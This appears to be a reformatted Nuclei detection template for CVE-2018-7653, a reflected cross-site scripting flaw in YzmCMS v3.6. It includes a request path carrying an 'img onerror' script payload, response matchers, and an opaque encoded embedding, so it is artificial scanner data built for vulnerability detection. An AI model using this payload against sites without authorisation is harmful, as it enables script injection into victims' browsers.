# Slot: 3bd19fcab20daabb
## Domain
security/nuclei/medium

## Invariant
YzmCMS v3.6 - Cross-Site Scripting

## Context
tags: cve, cve2018, packetstorm, yzmcms, cms, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2018/CVE-2018-7653.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?m=search&c=index&a=initxqb4n<img%20src%3da%20onerror%3dalert(document.domain)>cu9rs&modelid=1&q=tes']

## Gate
- word part=body values=['<img src=a onerror=alert(document.domain)>', 'YzmCMS'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4ukG/Bj69A30Dgj7FAoDBv4NDvoDCgXy+AX+8frPDPL+9Q8O9AcHFBIR+Af85AEHCfsL8/UIAgIOAPQH9APSGQsMBPj6BfMN9x8JCgPw+vHsBRLzBP74EA/6+PgZBuAGGPn3f/n89vgd/uPmDQwE/B3mBukEDQMQAQEV/A8G/B/6CgER/gQFBQT4EPv4BPvwAhLxEv3pAxvyAvELCAn5FAL2ATYD2f0Q+fTrBAPn8vMECPoN/AXvGgMC9fgHA/bt/gQLB/v6EtosGv8H1vgM7gEU9vwZ8+0J/iAOAeYV6ZD8/wHs+Ab5BwccEPrP/AcO6vsH9vHo/BD9KAv58wcDEtsHDfsNAgrkAAPiBPf99w3w+BH/Cw4B7AIA+Qb38OoH+A7wI/71IwUBBwb0+/gLAQgFDAkE6AYS/ffp6vUSAKgGDwz58hLn4wwNDfP+CxcZ+gb8AQg6DAcM7BoE/+8ADgkJBvb6Cv3nCur9//EC9w/y+wLn/BYSB+j7Aw/xDQnh

## Metadata
- source: marked
- severity: medium
